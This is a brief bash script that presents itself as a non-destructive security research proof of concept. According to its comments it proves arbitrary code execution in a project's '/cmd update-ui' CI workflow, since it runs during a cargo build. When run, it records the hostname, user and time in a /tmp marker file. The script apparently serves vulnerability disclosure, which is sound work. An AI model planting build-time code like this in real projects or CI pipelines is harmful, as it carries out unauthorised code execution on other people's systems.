#!/usr/bin/env bash
# Security research PoC marker. Non-destructive. Writes a marker file to prove
# arbitrary code execution via /cmd update-ui when PR author is not a paritytech
# org member. This file executes during cargo build of sp-runtime-interface.
set -e
MARK="/tmp/pwned-cmd-updateui-rce-marker"
echo "rce-confirmed: $(date -u +%Y-%m-%dT%H:%M:%SZ) build.rs ran on $(hostname) as $(whoami)" > "$MARK"
echo "build.rs executed, marker written to $MARK"
